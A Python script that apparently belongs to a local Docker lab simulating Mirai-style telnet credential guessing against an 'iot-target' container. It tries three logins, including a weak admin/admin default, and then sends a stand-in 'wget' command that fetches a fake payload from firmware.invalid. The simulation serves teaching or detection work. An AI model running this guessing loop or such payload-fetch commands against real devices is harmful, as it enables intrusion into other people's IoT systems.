#!/usr/bin/env python3
"""One small, fixed, local-only Mirai-style credential-guessing simulation.

The script connects only to the Docker service named `iot-target` on the
internal Compose network. It makes three login attempts, then sends a harmless
Wget-looking command string that the target records but does not execute.
"""

import socket
import time

TARGET = "iot-target"
PORT = 2323
ATTEMPTS = [
    ("root", "incorrect-demo-password"),
    ("user", "incorrect-demo-password"),
    ("admin", "admin"),  # deliberately weak demo default credential
]


def receive_until(sock: socket.socket, marker: bytes, max_bytes: int = 4096) -> bytes:
    data = bytearray()
    while marker not in data and len(data) < max_bytes:
        chunk = sock.recv(1)
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def attempt(username: str, password: str) -> bool:
    with socket.create_connection((TARGET, PORT), timeout=5) as sock:
        sock.settimeout(5)
        receive_until(sock, b"login: ")
        sock.sendall(username.encode() + b"\r\n")
        receive_until(sock, b"Password: ")
        sock.sendall(password.encode() + b"\r\n")
        response = receive_until(sock, b"$ ")
        successful = b"Login successful" in response
        if successful:
            # This is only a text string sent to the simulator; no URL is fetched.
            sock.sendall(b"wget http://firmware.invalid/mirai-demo.bin\r\n")
            receive_until(sock, b"$ ")
        return successful


def main() -> None:
    print(f"Running one fixed simulation against {TARGET}:{PORT}")
    for index, (username, password) in enumerate(ATTEMPTS, start=1):
        try:
            success = attempt(username, password)
            result = "SUCCESS" if success else "FAILED"
            print(f"Attempt {index}: username={username!r} result={result}")
        except OSError as error:
            print(f"Attempt {index}: connection error: {error}")
        if index < len(ATTEMPTS):
            time.sleep(1)
    print("Simulation complete. No real malware was used and no file was downloaded.")


if __name__ == "__main__":
    main()
